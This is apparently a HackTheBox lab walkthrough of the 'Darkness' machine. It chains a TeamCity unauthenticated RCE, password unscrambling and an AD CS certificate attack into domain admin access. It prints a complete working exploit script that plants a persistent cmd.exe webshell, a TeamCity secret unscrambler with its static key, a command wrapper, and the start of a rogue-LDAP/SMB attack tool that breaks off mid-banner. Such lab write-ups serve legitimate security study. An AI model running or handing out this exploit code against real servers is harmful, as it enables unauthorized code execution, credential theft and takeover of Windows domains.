---
title: "Darkness HackTheBox"
date: 2026-12-27 19:30:00 +0530
tags: [WriteUp, Darkness, HTB, Enumeration, Active Directory, TeamCity, CVE-2026-63077, CVE-2026-54121, Certighost, ADCS, PKINIT, DCSync, WinRM, Password Decryption, Privilege Escalation, Windows]
categories: [WriteUps, HackTheBox]
image:
  path: /assets/images/Darkness_HTB/preview_darkness.png
---
# Darkness HackTheBox

`Darkness` is an easy-difficulty Windows machine that starts with a static marketing site on IIS. The interesting part is not on the main site at all, though. IIS is reverse-proxying a hidden TeamCity instance behind a host header, and that TeamCity build is vulnerable to CVE-2026-63077, an unauthenticated RCE through the agent polling protocol.

From there, the chain goes through a scrambled TeamCity VCS password, a low-privileged domain user, and then CVE-2026-54121, also known as **Certighost**. The AD CS bug lets a normal domain user get a certificate for `DC01$`, which is enough to PKINIT as the domain controller and DCSync the Administrator hash.

**Attack path:** Hidden DNS record → TeamCity RCE → scrambled VCS password → `l.dustiness` → Certighost → `DC01$` certificate → PKINIT → DCSync → Administrator.

![Darkness HackTheBox](/assets/images/Darkness_HTB/preview_darkness.png)

## Recon

### Nmap

I started with a full TCP scan and default scripts against the target.

```bash
nmap -sC -sV -p- --min-rate 5000 -T4 -oN nmap/darkness 10.129.7.18
```

The scan returned the classic domain controller footprint: DNS on 53, HTTP on 80, Kerberos on 88, RPC on 135, SMB on 139/445, LDAP on 389/636, Global Catalog on 3268/3269, WinRM on 5985, and AD Web Services on 9389. There were also the usual dynamic RPC ports.

The domain is `DARKNESS.HTB` and the domain controller is `DC01`. The clock was almost 8 hours ahead of my machine, so I synced the time before doing anything Kerberos-related.

```bash
sudo ntpdate 10.129.7.18
```

I added the basic entries to `/etc/hosts`.

```text
10.129.7.18 darkness.htb DC01.darkness.htb dc01
```

SMB signing was enabled and required. Null SMB and LDAP authentication were both allowed, but normal share and directory enumeration was denied. I ran `kerbrute` against a username list as well, which confirmed that `l.dustiness` was a valid domain user, but I did not have a password for that account yet.

### The hidden DNS record

Since anonymous LDAP was allowed, I checked the DNS zones directly instead of only looking at the main domain partition.

```bash
ldapsearch -x -H ldap://10.129.7.18 \
  -b "DC=DomainDnsZones,DC=DARKNESS,DC=HTB" \
  -s sub "(objectClass=dnsNode)" name dnsRecord
```

Among the normal `_ldap`, `_gc`, `_kerberos` and `_msdcs` records, there was one host that did not belong to the marketing site.

```text
# devops-portal, DARKNESS.HTB, MicrosoftDNS, DomainDnsZones.DARKNESS.HTB
dn: DC=devops-portal,DC=DARKNESS.HTB,CN=MicrosoftDNS,DC=DomainDnsZones,DC=DARKNESS,DC=HTB
name: devops-portal
dnsRecord:: BAABAAXwAACyAAAAAAAOEAAAAAAAAAAAfwAAAQ==
```

So there is a hidden `devops-portal.darkness.htb` record pointing to the domain controller. I added it to `/etc/hosts` as well.

```text
10.129.7.18 devops-portal.darkness.htb devops-portal
```

### TeamCity behind IIS ARR

Browsing to `http://devops-portal.darkness.htb/` showed a TeamCity login page. The responses also carried `X-Powered-By: ARR/3.0`, which confirmed IIS Application Request Routing was sitting in front of TeamCity. The TeamCity process itself was listening on localhost.

A quick version check confirmed the build.

```bash
curl -s http://devops-portal.darkness.htb/app/rest/server/version
```

```text
TeamCity 2026.1.2 (build 222647)
```

That version is vulnerable to CVE-2026-63077.

## Foothold: CVE-2026-63077

CVE-2026-63077 is an unauthenticated RCE in TeamCity's agent polling protocol. The short version is that an unauthenticated client can register a fake agent with `/app/agents/v1/register`, receive an agent session, and then send an XML command to `/app/agents/v1/commands/error`. That XML gets deserialized with XStream, and the gadget chain used by the public Rapid7 PoC abuses HSQLDB, DBCP, FreeMarker and Commons Collections to write a `.jspws` file into TeamCity's webroot. Requesting that JSP then runs the command with the privileges of the TeamCity service account.

I used the public Rapid7 proof of concept: [Rapid7 analysis](https://www.rapid7.com/blog/post/ra-unauthenticated-rce-in-jetbrains-teamcity-cve-2026-63077/) and the PoC repository [sfewer-r7/CVE-2026-63077](https://github.com/sfewer-r7/CVE-2026-63077). The original JSP deletes itself after executing one command, so I modified the JSP slightly to stay on disk and read a `?c=` query parameter. That gave me a persistent command shell instead of a one-shot execution.

```bash
python3 webshell.py http://devops-portal.darkness.htb
```

```text
[+] Registering session: /app/agents/v1/register returned session ...
[+] Triggering deserialization: /app/agents/v1/commands/error returned HTTP 500
[+] Triggering JSPWS payload: /c153a74d8627.jspws returned HTTP 200
```

The dropped JSP accepts a command through `c`.

```bash
curl -s --get --data-urlencode "c=whoami" \
  http://devops-portal.darkness.htb/c153a74d8627.jspws
```

The response includes some HSQLDB output before the command output, but the result is clear:

```text
darkness\svc_teamcity
```

The JSP runs `cmd.exe /c <command>`, so commands like `whoami`, `dir`, `type` and `reg query` work fine. For anything with quotes or redirections, it is easier to use PowerShell encoded commands.

<style>
.script-details > summary {
  list-style: none;
  display: inline-block;
  margin: 0.5rem 0;
  padding: 0.5rem 1rem;
  border-radius: 0.375rem;
  background: var(--btn-bg, #2563eb);
  color: var(--btn-color, #fff);
  font-weight: 600;
  cursor: pointer;
  user-select: none;
}
.script-details > summary::-webkit-details-marker { display: none; }
.script-details > summary::marker { content: ""; }
.script-details > summary:hover { filter: brightness(0.92); }
.script-details[open] > summary::before { content: "\25BE  "; }
.script-details:not([open]) > summary::before { content: "\25B8  "; }
</style>

### webshell.py

<details class="script-details" markdown="1">
<summary>View full webshell.py</summary>

```python
#!/usr/bin/env python3
r"""PoC for TeamCity CVE-2026-63077.

The script builds the complete XStream gadget graph in memory, registers a
synthetic polling agent, sends the graph to the unauthenticated error-command
endpoint, and requests a randomized one-shot ``.jspws`` terminal.

The command is supplied with ``--cmd`` and defaults to:

    notepad.exe

It deletes its own source before execution and emits a per-run response token
only after ``Runtime.exec()`` successfully creates the process. It deliberately
does not wait for the process to exit, so interactive commands do not block the
HTTP response.
"""

from __future__ import annotations

import argparse
import json
import secrets
import ssl
import sys
import textwrap
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path
from xml.sax.saxutils import escape


def xml_text(value: str) -> str:
    """Encode dynamic element text, including quotes for easy auditing."""

    return escape(value, {'"': "&quot;", "'": "&apos;"})


def sql_string(value: str) -> str:
    """Return an HSQLDB single-quoted string literal."""

    return "'" + value.replace("'", "''") + "'"


def java_string(value: str) -> str:
    """Return a Java-compatible double-quoted string literal.

    JSON and Java use the same escapes for the ASCII values used by the PoC.
    Keeping this as a function makes the Java -> SQL -> XML encoding layers
    explicit instead of relying on a pre-escaped payload blob.
    """

    return json.dumps(value, ensure_ascii=True)


def random_token() -> str:
    """Return an independent identifier suitable for Java, SQL, and XML."""

    return secrets.token_hex(6)


def random_tokens(count: int) -> tuple[str, ...]:
    """Return distinct random identifiers in generation order."""

    values: list[str] = []
    while len(values) < count:
        value = random_token()
        if value not in values:
            values.append(value)
    return tuple(values)


def build_registration_xml() -> bytes:
    """Build a unique synthetic-agent registration document."""

    agent_name, auth_token = map(xml_text, random_tokens(2))
    return f"""<?xml version="1.0" encoding="UTF-8"?>
<agentDetails agentName="{agent_name}" agentAddress="127.0.0.1" agentPort="9090" authToken="{auth_token}" pingCode="">
  <alternativeAddresses/>
  <availableRunners/>
  <availableVcs/>
  <buildParameters/>
  <configParameters/>
</agentDetails>
""".encode("utf-8")


def build_jsp_scriptlet(
    jsp_path: str, guard: str, response_token: str, command: str
) -> str:
    """Build a persistent command webshell JSP (GET ?c=<cmd>)."""
    scriptlet = f"""
        <%
          out.print({java_string(response_token)});
          String c = request.getParameter("c");
          if (c != null) {{
            java.lang.Process p = java.lang.Runtime.getRuntime().exec(new java.lang.String[]{{"cmd.exe", "/c", c}});
            java.io.InputStream is = p.getInputStream();
            int ch;
            while ((ch = is.read()) != -1) {{ out.print((char) ch); }}
          }}
        %>
    """
    return " ".join(
        line.strip() for line in textwrap.dedent(scriptlet).splitlines()
        if line.strip()
    )


def build_payload(webroot_relative: str, command: str) -> tuple[bytes, str, bytes]:
    """Build and return ``(payload_xml, jsp_uri, expected_response_token)``.

    The surrounding Python comments document each gadget stage. Dynamic SQL is
    encoded in three deliberate steps: Java string literals, HSQLDB string
    literals, then XML element text.
    """

    if not webroot_relative or any(
        character in webroot_relative for character in "\x00\r\n"
    ):
        raise ValueError("webroot-relative must be a non-empty single line")
    if not command or any(character in command for character in "\x00\r\n"):
        raise ValueError("cmd must be a non-empty single line")

    (
        file_id,
        guard,
        response_token,
        database_name,
        table_id,
        column_id,
        *map_keys,
    ) = random_tokens(9)

    filename = f"{file_id}.jspws"
    jsp_uri = f"/{filename}"
    normalized_webroot = webroot_relative.replace("\\", "/").rstrip("/")
    if not normalized_webroot:
        raise ValueError("webroot-relative must identify a directory")
    output_path = f"{normalized_webroot}/{filename}"

    table_name = f"T{table_id.upper()}"
    column_name = f"C{column_id.upper()}"
    jsp = build_jsp_scriptlet(jsp_uri, guard, response_token, command)
    init_sql = (
        f"CREATE TABLE IF NOT EXISTS {table_name}({column_name} VARCHAR(4000))",
        f"INSERT INTO {table_name} VALUES ({sql_string(jsp)})",
        f"SCRIPT {sql_string(output_path)}",
    )

    # Stage 1 uses a Throwable permitted by XStream 1.4.20.3's default
    # hierarchy permission. Its exact declared fields allocate the otherwise
    # denied HSQL storage and BasicDataSource objects without a new class node.
    #
    # Stage 2 uses exact FreeMarker fields and reference-only nodes to relocate
    # BasicDataSource into a BooleanModel without repeating its type check.
    #
    # Stage 3 reconstructs a HashSet. TiedMapEntry.hashCode() asks HashAdapter
    # for "connection", so BeanModel invokes BasicDataSource.getConnection()
    # and DBCP runs the three HSQLDB initialization statements above.
    payload = f"""<?xml version="1.0" encoding="UTF-8"?>
<linked-hash-map>
  <entry>
    <string>{map_keys[0]}</string>
    <jetbrains.buildServer.serverSide.metadata.impl.metadata.HSQLMetadataStorage_-SchemaMismatchException>
      <outer-class>
        <myHSQLStorage>
          <myDataSource>
            <defaultTransactionIsolation>-1</defaultTransactionIsolation>
            <cacheState>true</cacheState>
            <driverClassName>org.hsqldb.jdbc.JDBCDriver</driverClassName>
            <lifo>true</lifo>
            <maxTotal>8</maxTotal>
            <maxIdle>8</maxIdle>
            <minIdle>0</minIdle>
            <initialSize>0</initialSize>
            <maxWaitMillis>-1</maxWaitMillis>
            <poolPreparedStatements>false</poolPreparedStatements>
            <clearStatementPoolOnReturn>false</clearStatementPoolOnReturn>
            <maxOpenPreparedStatements>-1</maxOpenPreparedStatements>
            <testOnCreate>false</testOnCreate>
            <testOnBorrow>true</testOnBorrow>
            <testOnReturn>false</testOnReturn>
            <timeBetweenEvictionRunsMillis>-1</timeBetweenEvictionRunsMillis>
            <numTestsPerEvictionRun>3</numTestsPerEvictionRun>
            <minEvictableIdleTimeMillis>1800000</minEvictableIdleTimeMillis>
            <softMinEvictableIdleTimeMillis>-1</softMinEvictableIdleTimeMillis>
            <evictionPolicyClassName>org.apache.commons.pool2.impl.DefaultEvictionPolicy</evictionPolicyClassName>
            <testWhileIdle>false</testWhileIdle>
            <password/>
            <url>{xml_text(f'jdbc:hsqldb:mem:{database_name}')}</url>
            <userName>SA</userName>
            <validationQueryTimeoutSeconds>-1</validationQueryTimeoutSeconds>
            <connectionInitSqls>
              <string>{xml_text(init_sql[0])}</string>
              <string>{xml_text(init_sql[1])}</string>
              <string>{xml_text(init_sql[2])}</string>
            </connectionInitSqls>
            <accessToUnderlyingConnectionAllowed>false</accessToUnderlyingConnectionAllowed>
            <maxConnLifetimeMillis>-1</maxConnLifetimeMillis>
            <logExpiredConnections>true</logExpiredConnections>
            <autoCommitOnReturn>true</autoCommitOnReturn>
            <rollbackOnReturn>true</rollbackOnReturn>
            <fastFailValidation>false</fastFailValidation>
            <connectionProperties/>
            <closed>false</closed>
          </myDataSource>
          <myStopped>false</myStopped>
          <myDatabaseOpen>false</myDatabaseOpen>
        </myHSQLStorage>
      </outer-class>
    </jetbrains.buildServer.serverSide.metadata.impl.metadata.HSQLMetadataStorage_-SchemaMismatchException>
  </entry>

  <entry>
    <string>{map_keys[1]}</string>
    <freemarker.ext.beans.HashAdapter>
      <wrapper>
        <sharedIntrospectionLock/>
        <classIntrospector>
          <exposureLevel>0</exposureLevel>
          <exposeFields>false</exposeFields>
          <treatDefaultMethodsAsBeanMembers>false</treatDefaultMethodsAsBeanMembers>
          <incompatibleImprovements>
            <major>2</major>
            <minor>3</minor>
            <micro>0</micro>
            <intValue>2003000</intValue>
            <calculatedStringValue>2.3.0</calculatedStringValue>
            <hashCode>0</hashCode>
          </incompatibleImprovements>
          <hasSharedInstanceRestrictions>false</hasSharedInstanceRestrictions>
          <shared>false</shared>
          <sharedLock reference="../../sharedIntrospectionLock"/>
          <cache/>
          <cacheClassNames/>
          <classIntrospectionsInProgress/>
          <modelFactories/>
          <clearingCounter>0</clearingCounter>
        </classIntrospector>
        <falseModel>
          <object reference="../../../../../entry/jetbrains.buildServer.serverSide.metadata.impl.metadata.HSQLMetadataStorage_-SchemaMismatchException/outer-class/myHSQLStorage/myDataSource"/>
          <wrapper reference="../.."/>
          <value>false</value>
        </falseModel>
        <writeProtected>false</writeProtected>
        <defaultDateType>0</defaultDateType>
        <methodsShadowItems>true</methodsShadowItems>
        <simpleMapWrapper>false</simpleMapWrapper>
        <strict>false</strict>
        <preferIndexedReadMethod>true</preferIndexedReadMethod>
        <incompatibleImprovements reference="../classIntrospector/incompatibleImprovements"/>
      </wrapper>
      <model reference="../wrapper/falseModel"/>
    </freemarker.ext.beans.HashAdapter>
  </entry>

  <entry>
    <string>{map_keys[2]}</string>
    <set>
      <org.apache.commons.collections.keyvalue.TiedMapEntry>
        <map class="freemarker.ext.beans.HashAdapter" reference="../../../../entry[2]/freemarker.ext.beans.HashAdapter"/>
        <key class="string">connection</key>
      </org.apache.commons.collections.keyvalue.TiedMapEntry>
    </set>
  </entry>

</linked-hash-map>
""".encode("utf-8")
    return payload, jsp_uri, response_token.encode("utf-8")


def request(
    url: str,
    *,
    timeout: float,
    body: bytes | None = None,
    headers: dict[str, str] | None = None,
) -> tuple[int, dict[str, str], bytes]:
    """Make one request with an unverified TLS context and retain error bodies."""

    method = "POST" if body is not None else "GET"
    req = urllib.request.Request(
        url, data=body, headers=headers or {}, method=method
    )
    try:
        response = urllib.request.urlopen(
            req,
            timeout=timeout,
            context=ssl._create_unverified_context(),
        )
        status = response.status
    except urllib.error.HTTPError as error:
        response = error
        status = error.code

    try:
        response_headers = {
            key.lower(): value for key, value in response.headers.items()
        }
        return status, response_headers, response.read()
    finally:
        response.close()


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument(
        "base_url",
        help="TeamCity base URL, for example http://192.168.86.171:8111",
    )
    parser.add_argument(
        "--cmd",
        default="notepad.exe",
        help="operating-system command passed to Runtime.exec() (default: notepad.exe)",
    )
    parser.add_argument(
        "--webroot-relative",
        default="../webapps/ROOT",
        help=(
            "TeamCity webroot relative to HSQLDB's process working directory "
            "(default: ../webapps/ROOT for the stock Windows installation)"
        ),
    )
    parser.add_argument(
        "--dump-payload",
        type=Path,
        help="optional path for the generated XML payload",
    )
    parser.add_argument(
        "--response-out",
        type=Path,
        help="optional path for the final JSP response body",
    )
    parser.add_argument(
        "--http-timeout",
        type=float,
        default=15.0,
        help="timeout in seconds for each HTTP request",
    )
    args = parser.parse_args()
    base = args.base_url.rstrip("/")
    
    print("=======================================================================================")
    print("Rapid7 Labs - JetBrains TeamCity unauthenticated RCE via agent polling (CVE-2026-63077)")
    print("=======================================================================================")
    print(f"[+] Targeting: {base}")    
    
    command_id = str(secrets.randbelow(900_000) + 100_000)

    try:
        if args.http_timeout <= 0:
            raise ValueError("http-timeout must be greater than zero")

        parsed = urllib.parse.urlparse(base)
        if parsed.scheme not in ("http", "https") or not parsed.hostname:
            raise ValueError("target must be an HTTP(S) URL with a host")
        if parsed.username or parsed.password:
            raise ValueError("credentials are not accepted in the target URL")
        if parsed.query or parsed.fragment:
            raise ValueError("target URL must not contain a query or fragment")

        payload, jsp_path, expected_response = build_payload(
            args.webroot_relative, args.cmd
        )
        registration = build_registration_xml()
        if args.dump_payload:
            args.dump_payload.write_bytes(payload)
    except (OSError, ValueError) as exc:
        print(str(exc), file=sys.stderr)
        return 1

    try:
        status, headers, body = request(
            f"{base}/app/agents/v1/register",
            timeout=args.http_timeout,
            body=registration,
            headers={"Content-Type": "application/xml"},
        )
        session = headers.get("teamcity-agentsessionid")
        if status != 200 or not session:
            print(f"[-] registration failed: HTTP {status}", file=sys.stderr)
            if body:
                print(
                    body.decode("utf-8", errors="replace")[:400],
                    file=sys.stderr,
                )
            return 1

        command_status, _, command_body = request(
            f"{base}/app/agents/v1/commands/error",
            timeout=args.http_timeout,
            body=payload,
            headers={
                "Content-Type": "application/xml",
                "TeamCity-AgentSessionId": session,
                "TeamCity-AgentCommandId": command_id,
            },
        )

        jsp_status, _, jsp_body = request(
            f"{base}{jsp_path}", timeout=args.http_timeout
        )
        if args.response_out:
            args.response_out.write_bytes(jsp_body)
    except OSError as exc:
        print(f"[-] request failed: {exc}", file=sys.stderr)
        return 1

    print(f"[+] Registering session: /app/agents/v1/register returned session {session}")
    print(f"[+] Triggering deserialization: /app/agents/v1/commands/error returned HTTP {command_status}")
    print(f"[+] Triggering JSPWS payload: {jsp_path} returned HTTP {jsp_status}")
    if jsp_status == 200 and expected_response in jsp_body:
        print(f"[+] Command executed: {args.cmd}")
        return 0

    print("[-] per-run token was not returned by the one-shot JSP", file=sys.stderr)
    if command_body:
        print(
            command_body.decode("utf-8", errors="replace")[:400],
            file=sys.stderr,
        )
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
```

</details>

I also used a small wrapper script to send commands through the webshell and strip the HSQLDB output around the response token.

```bash
#!/bin/bash
WS='http://devops-portal.darkness.htb/c153a74d8627.jspws'
TOKEN='b49a1f036aac'
curl -s --max-time 90 --get --data-urlencode "c=$1" "$WS" | python3 -c '
import sys
data=sys.stdin.buffer.read().decode("utf-8","replace")
tok=sys.argv[1]
i=data.find(tok)
if i<0:
    print("[no token]"); print(data[-2000:]); sys.exit()
out=data[i+len(tok):]
out=out.replace("\r\n","\n").replace("\r","\n").rstrip("\n")
if out.endswith("\x27)"): out=out[:-2]
elif out.endswith("\x27"): out=out[:-1]
sys.stdout.write(out)
' "$TOKEN"
```

## Enumeration as svc_teamcity

First, let's see what the service account can do locally.

```cmd
whoami /all
whoami /priv
```

`svc_teamcity` is a normal domain user with a medium integrity token. It is not a local administrator. The token has `SeMachineAccountPrivilege` disabled, `SeChangeNotifyPrivilege` and `SeIncreaseWorkingSetPrivilege`, which is not very useful on its own. The account is in `Domain Users`, `Remote Management Users` is not present for this account, and most of its group membership is standard.

TeamCity itself is installed in `C:\TeamCity` and stores its data in:

```text
C:\ProgramData\JetBrains\TeamCity
```

The service was stopped as a Windows service, but a scheduled task named `\TeamCity` starts it at logon as `svc_teamcity`:

```text
cmd.exe /c C:\TeamCity\bin\start-teamcity.cmd
```

`C:\TeamCity\start_teamcity.ps1` was writable by `svc_teamcity`, but since the task runs as the same user, overwriting it does not give us any privilege escalation.

### TeamCity superuser token and REST API

The TeamCity logs are readable by `svc_teamcity`. In `logs\teamcity-server.log`, there was a current superuser authentication token. That token can be used against the TeamCity REST API using HTTP Basic auth with an empty username and the token as the password.

```bash
TOKEN='<SUPERUSER_TOKEN>'
```

```bash
curl -s -u ":$TOKEN" http://devops-portal.darkness.htb/app/rest/users
```

The `l.dustiness` account is a TeamCity `SYSTEM_ADMIN`. The other users are `m.ashford`, `a.fontaine`, `c.fortuna` and `k.sato`, but none of them had interesting global roles.

Next, the VCS roots.

```bash
curl -s -u ":$TOKEN" http://devops-portal.darkness.htb/app/rest/vcs-roots
```

```xml
<vcs-roots count="1">
  <vcs-root id="PlatformEngineering_InfraScripts" name="Infrastructure Deploy Scripts"
            href="/app/rest/vcs-roots/id:PlatformEngineering_InfraScripts"/>
</vcs-roots>
```

Looking at the VCS root details showed a Git repository on the domain controller, using `DARKNESS\l.dustiness` for authentication.

```bash
curl -s -u ":$TOKEN" \
  http://devops-portal.darkness.htb/app/rest/vcs-roots/id:PlatformEngineering_InfraScripts
```

```xml
<properties count="6">
  <property name="authMethod" value="PASSWORD"/>
  <property name="branch" value="refs/heads/main"/>
  <property name="secure:password"/>
  <property name="url" value="https://dc01.darkness.htb/platform/infra-scripts.git"/>
  <property name="userForTags" value="DARKNESS\l.dustiness"/>
  <property name="username" value="DARKNESS\l.dustiness"/>
</properties>
```

The REST API hides the value of `secure:password`, which is expected. The scrambled value is stored in TeamCity's HSQLDB data file:

```text
C:\ProgramData\JetBrains\TeamCity\system\buildserver.data
```

I copied that file into TeamCity's webroot through the JSP shell, downloaded it, and searched it for the TeamCity password prefix `zxx`.

```bash
strings buildserver.data | grep -oE 'zxx[0-9a-f]+' | sort -u
```

```text
zxx52eaeefe21fee6514a13c8559d3e28f2
```

TeamCity's `secure:` values are not really encrypted with a secret key. They are scrambled with 3DES using a static key that ships with TeamCity itself, so anyone who can read the value can reverse it. There are several public unscrambler scripts for this; I used [jacksingleton/teamcity-unscrambler](https://github.com/jacksingleton/teamcity-unscrambler). Running the value through it gives the plaintext password.

```bash
python3 unscrambler.py zxx52eaeefe21fee6514a13c8559d3e28f2
```

```text
k7m3np9qx2vw
```

### unscrambler.py

<details class="script-details" markdown="1">
<summary>View full unscrambler.py</summary>

```python
#!/usr/bin/python3

from Crypto.Cipher.DES3 import DES3Cipher
from codecs import decode
from sys import argv

ciphertext = argv[1]

key_signed_byte_array = [61, 22, 11, 57, 110, 89, -20, -1, 0, 99, 111, -120, 55, 4, -9, 10, 11, 45, 71, -89, 21, -99, 54, 51]
key_byte_array = [ b & 0xff for b in key_signed_byte_array ]
key = bytes(key_byte_array)

des3_ciphertext = ciphertext.lstrip('zxx')
des3_cipherbytes = decode(des3_ciphertext, 'hex')

cipher = DES3Cipher(key)

plaintext_padded = cipher.decrypt(des3_cipherbytes)

plaintext = plaintext_padded[:-plaintext_padded[-1]]

print(plaintext.decode('utf-8'))
```

</details>

So the domain credentials are:

```text
DARKNESS\l.dustiness:k7m3np9qx2vw
```

## Shell as l.dustiness

Testing the credentials over SMB and WinRM confirmed the account is in `Remote Management Users`.

```bash
nxc smb 10.129.7.18 -u 'l.dustiness' -p 'k7m3np9qx2vw'
nxc winrm 10.129.7.18 -u 'l.dustiness' -p 'k7m3np9qx2vw' \
  -x 'type C:\Users\l.dustiness\Desktop\user.txt'
```

```text
WINRM  10.129.7.18  5985  DC01  [+] DARKNESS.HTB\l.dustiness:k7m3np9qx2vw (Pwn3d!)
```

That gave me `user.txt` from Lauren Dustiness's desktop. `l.dustiness` is still only a low-privileged domain user and not a local administrator on DC01, so the next step is privilege escalation.

## Privilege Escalation

### Standard AD enumeration

I collected BloodHound data and checked for ACL paths from `l.dustiness` and `svc_teamcity`. There was nothing useful. The account is only a member of `Domain Users` and `Remote Management Users`, and all the interesting ACEs belong to Domain Admins, Enterprise Admins or Administrators.

I also ran Certipy against the CA.

```bash
certipy find -u 'l.dustiness@darkness.htb' -p 'k7m3np9qx2vw' \
  -dc-ip 10.129.7.18 -vulnerable -stdout
```

The CA is `DARKNESS-CA`, web enrollment is disabled, and there are 11 enabled certificate templates. None of the standard ESC checks flagged anything.

The interesting template was `Machine`. It is enabled, schema version 1, allows enrollment for `Domain Computers`, and requires the SAN to be built from Active Directory rather than supplied in the request:

```text
Certificate Name Flag : SubjectAltRequireDns
                        SubjectRequireDnsAsCn
Enrollment Rights     : DARKNESS.HTB\Domain Admins
                        DARKNESS.HTB\Domain Computers
                        DARKNESS.HTB\Enterprise Admins
```

The `User` template is also schema version 1 and allows `Domain Users` to enroll, but trying ESC15 EKU injection against it did not work. The CA ignored the requested application policy and returned a normal certificate. The intended path here is not a normal ESC at all. It is **CVE-2026-54121, Certighost**.

### CVE-2026-54121 (Certighost)

Certighost abuses the way the CA builds the subject identity for templates that require a DNS SAN from Active Directory. When a certificate request is submitted for a template like `Machine`, the CA needs to look up the requesting computer account to build the SAN. The request can include custom `cdc` and `rmd` attributes. The `cdc` attribute tells the CA which host to contact, and the `rmd` attribute tells it which directory identity to resolve.

Instead of letting the CA talk to the real domain controller, we point `cdc` at our own machine and start two fake services:

- A rogue LDAP server on port 389, which answers the CA's directory lookups.
- A rogue SMB/LSA server on port 445, which handles the Netlogon machine-account authentication the CA performs.

The rogue SMB service validates the machine account against the real DC over Netlogon, so the authentication succeeds. The rogue LDAP service then answers the CA's lookup with the identity of the target domain controller instead of our fake computer. In this case, the target is `DC01$`, and the CA issues a certificate whose SAN is `DC01.DARKNESS.HTB` and whose security extension contains the SID of `DC01$`.

The public [MORRIGAN-ADCS](https://github.com/araizcorp/MORRIGAN-ADCS) tool implements the full chain, including the computer account creation, rogue listeners, certificate request, and PKINIT. The original CertiGhost research and PoC by @h0j3n and @aniqfakhrul are at [aniqfakhrul/CVE-2026-54121](https://github.com/aniqfakhrul/CVE-2026-54121).

```bash
git clone https://github.com/araizcorp/MORRIGAN-ADCS.git
cd MORRIGAN-ADCS
```

Because the rogue services need to bind ports 389 and 445, the tool has to run as root. I checked dependencies, callback reachability and port availability first.

```bash
python3 morrigan_adcs.py --check \
  -d darkness.htb -u l.dustiness \
  --dc-ip 10.129.7.18 --listener 10.10.15.49
```

A dry run validates the AD CS setup without creating a computer account or requesting a certificate.

```bash
python3 morrigan_adcs.py \
  -d darkness.htb -u l.dustiness -p 'k7m3np9qx2vw' \
  --dc-ip 10.129.7.18 --listener 10.10.15.49 \
  --dry-run --yes
```

Then the full run:

```bash
python3 morrigan_adcs.py \
  -d darkness.htb -u l.dustiness -p 'k7m3np9qx2vw' \
  --dc-ip 10.129.7.18 --listener 10.10.15.49 \
  --yes --show-secrets --debug \
  --output-dir morrigan-evidence
```

The debug output shows the whole chain in action.

```text
[*] Creating computer: GHOSTGYCWVEQA$
[*] Starting rogue servers (LSA:445 + LDAP:389)
[*] Requesting certificate (template=Machine, cdc=10.10.15.49)
[DEBUG] Rogue SMB NetLogon: validating DARKNESS\DC01$ (ParameterControl=0x820)
[DEBUG] Rogue SMB NetLogon: validation returned NTSTATUS 0x00000000 (STATUS_SUCCESS)
[DEBUG] Netlogon: validating DARKNESS\DC01$ (ParameterControl=0x820)
[DEBUG] Netlogon: validation returned NTSTATUS 0x00000000 (STATUS_SUCCESS)
[DEBUG] CA RPC: request_id=12, disposition=3 (CR_DISP_ISSUED)
    Saved: morrigan-evidence/dc01.pfx
```

Creating the computer account through LDAPS first failed with `WILL_NOT_PERFORM`, so the tool fell back to SAMR and succeeded. The important part is the CA response: `CR_DISP_ISSUED`, and the saved certificate is `dc01.pfx`.

### morrigan_adcs.py

<details class="script-details" markdown="1">
<summary>View full morrigan_adcs.py</summary>

```python
#!/usr/bin/env python3
"""MORRIGAN-ADCS — single-file CDC redirect validation engine.

AraizCorp operator edition for authorized laboratories. The implementation is
derived from the public CVE-2026-54121 research by @h0j3n and @aniqfakhrul,
then integrated with independent preflight, evidence, secret-handling and
artifact-management layers. See --about for attribution and scope.
"""
import argparse, calendar, getpass, importlib.util, json, logging, os, random, secrets, signal, traceback
import socket, string, struct, sys, threading, time
from binascii import unhexlify
from datetime import datetime, timedelta, timezone
from pathlib import Path
from random import getrandbits

from impacket import nt_errors, ntlm, smbserver, system_errors, uuid
from impacket.dcerpc.v5 import epm, lsad, nrpc, rpcrt, samr, transport
from impacket.dcerpc.v5.dtypes import DWORD, LPWSTR, NULL, PBYTE, RPC_SID, ULONG
from impacket.dcerpc.v5.ndr import NDRCALL, NDRSTRUCT
from impacket.dcerpc.v5.nrpc import checkNullString
from impacket.dcerpc.v5.rpcrt import (
    DCERPCServer, RPC_C_AUTHN_LEVEL_PKT_PRIVACY, TypeSerialization1,
)
from impacket.krb5 import constants
from impacket.krb5.asn1 import (
    AD_IF_RELEVANT, AP_REQ, AS_REP, TGS_REP, TGS_REQ,
    Authenticator, EncASRepPart, EncTicketPart,
    Ticket as TicketAsn1, seq_set, seq_set_iter,
)
from impacket.krb5.ccache import CCache
from impacket.krb5.crypto import Key, _enctype_table
from impacket.krb5.kerberosv5 import sendReceive
from impacket.krb5.pac import (
    NTLM_SUPPLEMENTAL_CREDENTIAL, PAC_CREDENTIAL_DATA,
    PAC_CREDENTIAL_INFO, PAC_INFO_BUFFER, PACTYPE,
)
from impacket.krb5.types import KerberosTime, Principal, Ticket
from impacket.uuid import uuidtup_to_bin
from pyasn1.codec.der import decoder, encoder
from pyasn1.type.univ import noValue

from cryptography import x509
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import padding, rsa as rsa_mod
from cryptography.hazmat.primitives.serialization import Encoding, NoEncryption, pkcs12
from cryptography.x509.oid import NameOID

from asn1crypto import algos as asn1algos, cms as asn1cms, core
from asn1crypto import keys as asn1keys, x509 as asn1x509

from Cryptodome.Cipher import ARC4
from Cryptodome.Hash import MD4

from impacket.ldap import ldap as impacket_ldap
from impacket.ldap.ldapasn1 import Scope


TAG = "explicit"
APPLICATION = 1

DH_P = int(
    "00ffffffffffffffffc90fdaa22168c234c4c6628b80dc1cd129024e088a67cc74020bbea6"
    "3b139b22514a08798e3404ddef9519b3cd3a431b302b0a6df25f14374fe1356d6d51c245e4"
    "85b576625e7ec6f44c42e9a637ed6b0bff5cb6f406b7edee386bfb5a899fa5ae9f24117c4b"
    "1fe649286651ece65381ffffffffffffffff", 16)
DH_G = 2
DEBUG = False
VERSION = "2.0.0-lab"
RED = "\033[38;5;196m"; WHITE = "\033[97m"; GRAY = "\033[90m"
GREEN = "\033[38;5;46m"; YELLOW = "\033[38;5;226m"; RESET = "\033[0m"
BANNER = rf"""{RED}
 ███╗   ███╗ ██████╗ ██████╗ ██████╗ ██╗ ██████╗  █████╗ ███╗   ██╗
